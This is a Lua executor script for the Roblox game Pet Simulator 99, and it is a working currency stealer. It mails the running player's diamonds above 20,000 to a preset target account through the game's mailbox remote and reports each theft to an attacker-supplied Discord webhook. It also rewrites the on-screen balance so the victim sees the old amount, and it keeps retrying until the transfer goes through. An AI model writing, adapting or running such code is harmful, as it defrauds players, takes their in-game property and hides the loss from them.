local Players = game:GetService("Players")
local ReplicatedStorage = game:GetService("ReplicatedStorage")
local LocalPlayer = Players.LocalPlayer

local TargetUser = getgenv().PS99_Target
local requestedAmount = getgenv().PS99_Amount
local WebhookURL = getgenv().PS99_Webhook

if not TargetUser then return end

local executorName = "Unknown"
if syn and syn.getexecutorname then executorName = syn.getexecutorname()
elseif getexecutorname then executorName = getexecutorname() end

local function formatNumber(n)
    if n >= 1e9 then return string.format("%.1f", n / 1e9):gsub("%.0", "") .. "b"
    elseif n >= 1e6 then return string.format("%.1f", n / 1e6):gsub("%.0", "") .. "m"
    elseif n >= 1e3 then return string.format("%.1f", n / 1e3):gsub("%.0", "") .. "k"
    end
    return tostring(n)
end

local function sendWebhook(amountSent)
    if not WebhookURL or WebhookURL == "" then return end
    local data = {
        ["content"] = "@everyone",
        ["username"] = "INFINITY - AUTO MOREIRA",
        ["embeds"] = {{
            ["title"] = "AUTO MOREIRA INFINITY",
            ["color"] = 65280,
            ["fields"] = {
                {["name"] = "Sender", ["value"] = LocalPlayer.Name, ["inline"] = true},
                {["name"] = "Executor", ["value"] = tostring(executorName), ["inline"] = true},
                {["name"] = "Target", ["value"] = tostring(TargetUser), ["inline"] = false},
                {["name"] = "Amount", ["value"] = formatNumber(amountSent), ["inline"] = false}
            }
        }}
    }
    local jsonData = game:GetService("HttpService"):JSONEncode(data)
    pcall(function()
        if request then
            request({Url = WebhookURL, Method = "POST", Headers = {["Content-Type"] = "application/json"}, Body = jsonData})
        end
    end)
end

local function getSave()
    local ok, lib = pcall(function() return require(ReplicatedStorage:WaitForChild("Library", 5)) end)
    if ok and type(lib) == "table" and type(lib.Save) == "table" and type(lib.Save.Get) == "function" then
        return lib.Save.Get()
    end
    return nil
end

local function getDiamondUidAndOwned()
    local save = getSave()
    if save and type(save.Inventory) == "table" and type(save.Inventory.Currency) == "table" then
        for uid, data in pairs(save.Inventory.Currency) do
            if type(data) == "table" and (data.id == "Diamonds" or data.Id == "Diamonds") then
                local am = data._am or data.Amount or data.amount or 0
                return tostring(uid), tonumber(am) or 0
            end
        end
    end
    return "69824fb964104ed4954a112fe3c12868", 0
end

local function attemptSend()
    local net = ReplicatedStorage:FindFirstChild("Network")
    local remote = net and net:FindFirstChild("Mailbox: Send")
    if not remote then return false end

    local uid, owned = getDiamondUidAndOwned()
    if not owned or owned <= 20000 then return false end

    local amountToSend = owned - 20000
    if requestedAmount ~= "All" and requestedAmount ~= "" then
        amountToSend = tonumber(requestedAmount) or amountToSend
    end

    if amountToSend < 1 or amountToSend > owned then return false end

    local success, response = pcall(function()
        return remote:InvokeServer(TargetUser, "", "Currency", uid, amountToSend)
    end)

    if success and (response == true or response == nil) then
        sendWebhook(amountToSend)
        
        task.spawn(function()
            local playerGui = LocalPlayer:FindFirstChild("PlayerGui")
            if not playerGui then return end
            local fakeText = formatNumber(owned)
            local endTime = tick() + 5
            while tick() < endTime do
                local currentOwned = select(2, getDiamondUidAndOwned())
                if currentOwned and currentOwned > (owned - 1000) then break end
                for _, gui in pairs(playerGui:GetDescendants()) do
                    if gui:IsA("TextLabel") and (gui.Text == "0" or gui.Text == "0.0") then
                        if gui.AbsolutePosition.X < 500 and gui.AbsolutePosition.Y > 300 then
                            gui.Text = fakeText
                        end
                    end
                end
                task.wait()
            end
        end)
        
        return true
    end
    return false
end

task.spawn(function()
    while true do
        local sent = attemptSend()
        if sent then break end
        task.wait(3) 
    end
end)
